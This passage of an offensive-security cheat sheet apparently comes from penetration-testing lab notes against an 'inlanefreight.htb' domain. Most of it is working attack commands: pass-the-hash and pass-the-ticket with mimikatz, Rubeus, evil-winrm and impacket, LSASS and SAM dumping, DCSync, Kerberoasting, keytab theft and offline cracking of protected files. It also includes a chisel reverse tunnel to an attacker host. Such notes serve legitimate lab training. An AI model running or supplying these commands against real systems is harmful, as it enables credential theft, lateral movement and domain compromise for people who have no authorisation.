nxc smb 172.16.1.0/24 -u Administrator --local-auth -H 30B3783CE2ABF1AF70F77D0660CF3453

# Execute command
nxc smb 10.129.201.126 -u Administrator --local-auth -H 30B3783CE2ABF1AF70F77D0660CF3453 -x whoami
```

### Linux — xfreerdp (RDP PtH)

```cmd
# First enable restricted admin mode on target
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
```

```bash
xfreerdp3 /v:10.129.201.126 /u:julio /pth:64F12CDDAA88057E06A81B54E73B949B   # FreeRDP 3 (plain `xfreerdp` on older installs)
```

> UAC note: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\LocalAccountTokenFilterPolicy` must be `1` for remote admin via PtH to work for local accounts **other than the built-in RID-500 Administrator** (RID 500 works by default unless `FilterAdministratorToken` is `1`). Domain accounts in the local Administrators group aren't affected.

### Linux — evil-winrm

```bash
evil-winrm -i 10.129.201.57 -u Administrator -H "64f12cddaa88057e06a81b54e73b949b"
```

---

## Pass the Ticket — Windows (Kerberos)

**TGT** (Ticket Granting Ticket) — First ticket, obtained at login, used to request TGS.
**TGS** (Ticket Granting Service) — Per-service ticket.

Both are stored/processed in LSASS. Admin = all users' tickets; non-admin = current user only.

### Export Tickets — mimikatz

```cmd
privilege::debug
sekurlsa::tickets /export       ← exports .kirbi files
```

- Filenames read `[LUID]-…-<user>@<service>-<domain>.kirbi`, e.g. `plaintext@krbtgt-inlanefreight.htb` = plaintext's **TGT** (service `krbtgt`), anything else = a service ticket
- A `$` at the end of the user part = a **computer account** ticket

### Dump Tickets — Rubeus

```cmd
Rubeus.exe dump /nowrap          ← base64 encoded tickets
```

### OverPass the Hash (Hash → TGT)

```cmd
# mimikatz — spawn process with hash as Kerberos key
privilege::debug
sekurlsa::ekeys                  ← dump AES/NTLM encryption keys
sekurlsa::pth /domain:inlanefreight.htb /user:plaintext /ntlm:3f74aa8f08f712f09cd5177b5c1ce50f

# Rubeus — request TGT from hash
Rubeus.exe asktgt /domain:inlanefreight.htb /user:plaintext /aes256:b21c99fc068e3ab2ca789bccbef67de43791fd911c6e15ead25641a8fda3fe60 /nowrap
```

### Pass the Ticket

```cmd
# Rubeus — inject TGT (rc4/ntlm hash)
Rubeus.exe asktgt /domain:inlanefreight.htb /user:plaintext /rc4:3f74aa8f08f712f09cd5177b5c1ce50f /ptt

# Rubeus — inject from .kirbi file
Rubeus.exe ptt /ticket:[0;6c680]-2-0-40e10000-plaintext@krbtgt-inlanefreight.htb.kirbi

# Rubeus — inject from base64 ticket
[Convert]::ToBase64String([IO.File]::ReadAllBytes("ticket.kirbi"))
Rubeus.exe ptt /ticket:<base64>

# mimikatz — inject from .kirbi file
kerberos::ptt "C:\Users\plaintext\Desktop\Mimikatz\[0;6c680]-2-0-40e10000-plaintext@krbtgt-inlanefreight.htb.kirbi"
```

### PowerShell Remoting with Injected Ticket

```cmd
# Create sacrificial process (new logon session, so you don't clobber your own tickets)…
Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
# …then, FROM THE NEW WINDOW, request + inject the ticket and PS-remote from there
Rubeus.exe asktgt /user:john /domain:inlanefreight.htb /aes256:9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc /ptt
```

```powershell
Enter-PSSession -ComputerName DC01
```

---

## Pass the Ticket — Linux (Kerberos)

Linux AD-joined systems use Kerberos. MIT krb5's default ticket store is a **ccache** file at `/tmp/krb5cc_<uid>` (SSSD logins add a random suffix).

> [!warning] Not every ccache is a file. Check `default_ccache_name` in `/etc/krb5.conf` and the `Ticket cache:` line of `klist`: **`KEYRING:`** (kernel keyring) and **`KCM:`** (sssd-kcm, the RHEL/Fedora default) live outside the filesystem, so the `/tmp` hunt below finds nothing. You have to act inside that user's session (e.g. `su` to them as root, then `klist`/use the ticket) instead of copying a file.

### Locate Tickets

```bash
env | grep -i krb5          # KRB5CCNAME env var → current ccache location
ls /tmp/ | grep krb5cc      # ccache files
find / -name "*.ccache" 2>/dev/null
```

### Import a ccache Ticket

```bash
# Backup current session ticket first
cp $KRB5CCNAME /tmp/krb5cc_backup

# Set new ticket
export KRB5CCNAME=/tmp/krb5cc_647401106_I8I133
klist                        # verify
```

### Use the Ticket from Kali (impacket)

Copy the ccache back to your box, or convert a Windows `.kirbi` (from Rubeus/mimikatz), then point impacket at it:

```bash
impacket-ticketConverter ticket.kirbi ticket.ccache     # kirbi ↔ ccache, either direction
export KRB5CCNAME=$PWD/ticket.ccache
impacket-psexec -k -no-pass inlanefreight.htb/julio@dc01.inlanefreight.htb
impacket-secretsdump -k -no-pass inlanefreight.htb/julio@dc01.inlanefreight.htb
```

> [!note] Kerberos needs **hostnames, not IPs**. Target the FQDN, make it resolve (an `/etc/hosts` entry or the DC as DNS), and add `-dc-ip <ip>` if the KDC can't be found. Through a pivot, run these under proxychains.

### Keytab Files

Keytab = Kerberos principal + encrypted key pairs for passwordless auth.

```bash
find / -name "*keytab*" -ls 2>/dev/null
crontab -l                  # look for kinit in cron — reveals keytab location
klist -k -t /etc/krb5.keytab    # read keytab
```

```bash
# Import a user's ticket via keytab (saves current ccache first)
cp $KRB5CCNAME /tmp/krb5cc_backup
kinit carlos@INLANEFREIGHT.HTB -k -t /opt/specialfiles/carlos.keytab
klist
```

### Extract Hashes from Keytab

```bash
python3 /opt/keytabextract.py /opt/specialfiles/carlos.keytab
./keytabextract.py file.keytab
```

Then crack extracted hashes with hashcat.

### Check Domain Join Status

```bash
realm list
ps -ef | grep -i "winbind\|sssd"
```

### Proxy for DC Access (Chisel)

When the victim can't reach the DC directly:

```bash
# Attacker
./chisel server --reverse -p 9001

# Victim
./chisel client 10.10.14.33:9001 R:socks      # SOCKS5 opens on the attacker at 127.0.0.1:1080
```

Then transfer the ccache and use proxychains for AD tools.

---

## Protected File Attacks

### Find Encrypted / Password-Protected Files

```bash
for ext in $(echo ".xls .xls* .xltx .csv .od* .doc .doc* .pdf .pot .pot* .pp*"); do
  echo -e "\nExtension: $ext"
  find / -name "*$ext" 2>/dev/null | grep -v "lib\|fonts\|share\|core"
done

grep -rnw "PRIVATE KEY" /* 2>/dev/null | grep ":1"
```

### john + conversion scripts

```bash
# Convert file format to john hash
office2john file.docx > file.hash
zip2john archive.zip > zip.hash
pdf2john file.pdf > pdf.hash
ssh2john id_rsa > id_rsa.hash
keepass2john database.kdbx > keepass.hash

john file.hash --wordlist=/usr/share/wordlists/rockyou.txt
john file.hash --show
```

### OpenSSL Encrypted Files

```bash
file GZIP.gzip
# GZIP.gzip: openssl enc'd data with salted password

for i in $(cat rockyou.txt); do
  openssl enc -aes-256-cbc -d -in GZIP.gzip -k $i 2>/dev/null | tar xz
done
```

> If nothing decrypts, match the options used at encryption time: OpenSSL < 1.1.0 derived the key with **MD5** (add `-md md5`), and files made with `-pbkdf2` need `-pbkdf2` too. A wrong guess fails silently, exactly like a wrong password.

### BitLocker (VHD/VHDx)

```bash
bitlocker2john -i Backup.vhd > backup.hashes
grep "bitlocker\$0" backup.hashes > backup.hash
hashcat -m 22100 backup.hash /usr/share/wordlists/rockyou.txt -o backup.cracked
```

### KeePass

```bash
keepass2john database.kdbx > keepass.hash
hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt   # KDBX v2/v3 ($keepass$*2*…)
hashcat -m 34300 keepass.hash /usr/share/wordlists/rockyou.txt   # KDBX v4 ($keepass$*4*…), the format current KeePass/KeePassXC databases usually use
```

---

## Quick Reference

| Goal | Command |
|---|---|
| Crack NTLM hash | `hashcat -m 1000 hashes.txt rockyou.txt` |
| Crack /etc/shadow | `unshadow passwd.bak shadow.bak > unshadowed.hashes; hashcat -m 1800 unshadowed.hashes rockyou.txt` |
| Dump SAM (offline) | `impacket-secretsdump -sam sam.save -security security.save -system system.save LOCAL` |
| Dump LSASS via minidump | `rundll32 comsvcs.dll, MiniDump <PID> C:\lsass.dmp full` then `pypykatz lsa minidump lsass.dmp` |
| Dump NTDS.dit remotely (DCSync) | `nxc smb 10.129.201.57 -u Administrator -p 'Password123' --ntds` |
| DCSync just krbtgt (→ golden) | `impacket-secretsdump -just-dc-user krbtgt DOM/user:Pass@<dc-ip>` |
| DCSync (mimikatz) | `lsadump::dcsync /domain:DOM /user:krbtgt` |
| Kerberoast | `impacket-GetUserSPNs domain.htb/user:pass -dc-ip <IP> -request -outputfile kb.txt` → `hashcat -m 13100 kb.txt rockyou.txt` |
| ASREPRoast | `impacket-GetNPUsers domain.htb/ -no-pass -usersfile users.txt -format hashcat` → `hashcat -m 18200` |
| Timeroast (computer/trust accts, no creds) | `python3 timeroast.py <dc-ip> -o t.txt` → `hashcat -m 31300 --username t.txt rockyou.txt` |
| Crack yescrypt `$y$` shadow hash | `john --format=crypt --wordlist=rockyou.txt unshadowed.hashes` |
| Use a stolen ccache from Kali | `export KRB5CCNAME=t.ccache; impacket-psexec -k -no-pass dom/user@host.fqdn` |
| GPP cpassword decrypt | `gpp-decrypt 'CPASSWORD_VALUE'` |
| Pass the Hash (Linux) | `impacket-psexec administrator@<IP> -hashes :<NTLM_HASH>` |
| Pass the Hash (mimikatz) | `sekurlsa::pth /domain:X /user:Y /ntlm:<hash> /run:cmd` |
| Pass the Ticket (Rubeus) | `Rubeus.exe ptt /ticket:<file>.kirbi` |
| OverPass the Hash → TGT | `Rubeus.exe asktgt /domain:X /user:Y /aes256:<key> /nowrap` |
| Extract Firefox saved creds | `python3 firefox_decrypt.py` |
| DPAPI masterkey decrypt | `impacket-dpapi masterkey -file MasterKey -sid <SID> -password 'pass'` |
| Crack macOS login hash | `mac2john user.plist > mac.hash; john --format=PBKDF2-HMAC-SHA512 mac.hash --wordlist=rockyou.txt` |
| Same, with hashcat | re-lay out to `$ml$<iter>$<salt>$<hash>` → `hashcat -m 7100 ml.hash rockyou.txt` |
| Crack macOS Keychain | `keychain2john login.keychain-db > kc.hash; hashcat -m 23100 --username kc.hash rockyou.txt` |
| Crack a `.dmg` (john only) | `dmg2john backup.dmg > d.hash; john --format=dmg d.hash --wordlist=rockyou.txt` |
| Crack password-protected file | `office2john file.docx > f.hash; john f.hash --wordlist=rockyou.txt` |
| Crack KeePass DB | `keepass2john database.kdbx > kp.hash; hashcat -m 13400 kp.hash rockyou.txt` (KDBX4 → `-m 34300`) |
| Extract creds from pcap | `python3 /opt/PCredz/Pcredz -f capture.pcap` |
| Linux memory cred dump | `sudo python3 mimipenguin.py` |

---

*Created: 2026-02-27*
*Updated: 2026-10-12*
*Model: claude-opus-5-5*
